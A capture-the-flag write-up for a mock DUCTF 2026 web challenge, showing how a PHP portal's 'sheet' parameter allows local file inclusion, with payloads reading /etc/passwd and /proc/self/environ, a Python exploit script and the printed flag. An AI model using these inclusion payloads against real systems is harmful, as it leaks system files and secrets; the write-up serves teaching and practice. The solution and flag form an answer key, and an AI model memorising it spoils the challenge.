---
title: "Read It Back To Me"
ctf: "DUCTF 2026 Mock"
date: 2026-10-22
category: web
difficulty: medium
points: 500
flag_format: "DUCTF{...}"
author: "ductf"
---

# Read It Back To Me

## Summary

The result portal passes the user-controlled `sheet` parameter directly to PHP
`include`. Although it rejects names containing `index`, an absolute procfs path
does not contain that string. Including the PHP process environment prints the
flag stored in `RCTF_FLAG`.

## Solution

### Step 1: Confirm local file inclusion

The two public links request result templates through the `sheet` parameter.
Requesting `?sheet=/etc/passwd` returns the contents of that file, proving that
the server includes arbitrary local paths. A request containing `index`, such as
`?sheet=../index.php`, is rejected, which is only a substring check and does not
prevent other absolute paths.

### Step 2: Include the running PHP process environment

The description says the secret lives in the engine's “breath”. On Linux, the
environment of the running PHP process is readable via `/proc/self/environ`.
It has no `index` substring, so the portal includes it and emits the
null-separated environment values, including `RCTF_FLAG`.

```python
import re
import requests

BASE = "https://resultportal-e61677f81682.inst.mock.ductf.com/"

response = requests.get(BASE, params={"sheet": "/proc/self/environ"}, timeout=15)
response.raise_for_status()

flag = re.search(r"DUCTF\{[^}]+\}", response.text)
assert flag, "Flag not found"
print(flag.group(0))
```

Output:

```text
DUCTF{7h3_resU17_poR7a1_R34d_a_D4t4_shee7_4loUd_a5_175_0wN_code}
```

## Flag

```text
DUCTF{7h3_resU17_poR7a1_R34d_a_D4t4_shee7_4loUd_a5_175_0wN_code}
```
